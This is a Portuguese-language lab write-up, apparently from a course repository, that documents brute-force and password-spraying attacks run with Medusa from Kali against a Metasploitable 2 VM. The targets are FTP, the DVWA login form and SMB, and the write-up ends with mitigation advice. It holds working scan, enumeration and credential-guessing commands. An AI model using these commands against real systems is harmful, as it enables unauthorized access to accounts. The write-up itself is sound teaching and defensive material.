# ataque-brute-force-medusa-kali
 Simulando um Ataque de Brute Force de Senhas com Medusa e Kali Linux - Curso Dio: Santander - Cibersegurança do Zero a prática


##  Objetivo
Este repositório documenta testes práticos de força bruta e password spraying em serviços comuns (FTP, Formulário Web e SMB), com foco em entender como esses ataques acontecem e quais medidas de proteção evitam invasões.

##  Ambiente
Para a simulação do ataque, foi utilizado o **Kali Linux** e **Metasploitable 2** no VirtualBox, com **rede interna (host-only)**.

##  NMAP
Para iniciar os testes com o Medusa, eu mapeei os serviços ativos no alvo: <br>
```bash
nmap -sV -p 21,22,80,445,139 192.168.56.101
```
Resultado: 
```text
PORT    STATE SERVICE     VERSION
21/tcp  open  ftp         vsftpd 2.3.4
22/tcp  open  ssh         OpenSSH 4.7p1 Debian 8ubuntu1 (protocol 2.0)
80/tcp  open  http        Apache httpd 2.2.8 ((Ubuntu) DAV/2)
139/tcp open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
445/tcp open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
```

Todas as portas (`21/tcp`, `22/tcp`, `80/tcp`, `139/tcp` e `445/tcp`) retornaram como `open`, confirmando os serviços que seriam testados nos cenários seguintes (FTP na 21, DVWA/HTTP na 80 e SMB nas 139/445).


### Cenários Executados
#### 1. Força Bruta em FTP:  
A primeira coisa que realizei foi a criação das wordlists simples:  
```bash
echo -e "user\nmsfadmin\nadmin\nroot" > users.txt
echo -e "123456\npassword\nqwerty\nmsfadmin" > pass.txt
```

Depois realizei a execução do ataque com Medusa:  
```bash
medusa -h 192.168.56.101 -U users.txt -P pass.txt -M ftp -t 6
```

- `-h`: IP do alvo (Metasploitable 2 na rede Host-Only)
- `-U` / `-P`: listas de usuários e senhas
- `-M ftp`: módulo do serviço FTP
- `-t 6`: quantidade de tentativas simultâneas (threads)

Resultado:
O Medusa retornou `SUCCESS` para a credencial `msfadmin/msfadmin`
Em seguida, validei o acesso conectando manualmente com `ftp 192.168.56.101` e confirmando o login.


#### 2. Formulário web (DVWA):  
Para testar o formulário de login web, utilizei as mesmas listas (`users.txt` e `pass.txt`) com o módulo `http` do Medusa:

```bash
medusa -h 192.168.56.101 -U users.txt -P pass.txt -M http \
  -m PAGE:'/dvwa/login.php' \
  -m FORM:'username=^USER^&password=^PASS^&Login=Login' \
  -m 'FAIL:Login failed' -t 6
```
- `-M http`: módulo para formulários web
- `-m PAGE`: caminho da página de login no alvo
- `-m FORM`: campos enviados no login (`^USER^` e `^PASS^` são substituídos pelas listas)
- `-m 'FAIL:Login failed'`: critério de falha usado na execução (conforme o laboratório)

**Resultado e validação:**
Durante a execução, o Medusa exibiu vários `SUCCESS` que na verdade eram falsos e o primeiro resultado não autenticou. Entao tive que validar manualmente no navegador até confirmar a credencial válida (`admin/password`).

#### 3. Password spraying em SMB
Primeiro enumerei os usuários e informações do serviço SMB com o `enum4linux`:

```bash
enum4linux -a 192.168.56.101 | tee enum4_output.txt
```

A partir dos usuários encontrados, criei uma lista focada de usuários e uma lista curta de senhas comuns:

```bash
echo -e "user\nmsfadmin\nservice" > smb_users.txt
echo -e "password\n123456\nWelcome123\nmsfadmin" > senhas_spray.txt
```

Em seguida, executei o *password spraying* com o módulo `smbnt` do Medusa e validei o acesso com o `smbclient`:

```bash
medusa -h 192.168.56.101 -U smb_users.txt -P senhas_spray.txt -M smbnt -t 2 -T 50
smbclient -L //192.168.56.101 -U msfadmin
```

**Resultado e validação:**
O Medusa encontrou a credencial válida `msfadmin/msfadmin`. Ao validar com o `smbclient`, o login foi aceito e listou os compartilhamentos do alvo:

```text
Sharename       Type      Comment
---------       ----      -------
print$          Disk      Printer Drivers
tmp             Disk      oh noes!
opt             Disk      
IPC$            IPC       IPC Service (metasploitable server (Samba 3.0.20-Debian))
ADMIN$          IPC       IPC Service (metasploitable server (Samba 3.0.20-Debian))
msfadmin        Disk      Home Directories
```
## Recomendações de Mitigação
- **Senhas:** Para evitar que listas pequenas como `123456`, `password` e `msfadmin` funcionem, devemos exigir senhas longas e complexas (com letras, números e símbolos), além de trocar imediatamente senhas padrão de fábrica.
- **Bloqueio de tentativas:** Como o Medusa conseguiu disparar várias tentativas seguidas sem ser barrado, o sistema deve aplicar atraso progressivo (*rate limiting*) ou bloqueio temporário após poucas falhas de login.
- **Formulário web:** Para impedir que ferramentas automáticas testem senhas na página de login, além de senha forte, vale ativar o CAPTCHA e utilizar o MFA.
- **Serviços e enumeração (FTP/SMB):** Como o `nmap` achou várias portas abertas e o `enum4linux` conseguiu listar os usuários sem senha, devemos desabilitar serviços desnecessários, restringir o acesso na rede e bloquear listagem anônima.
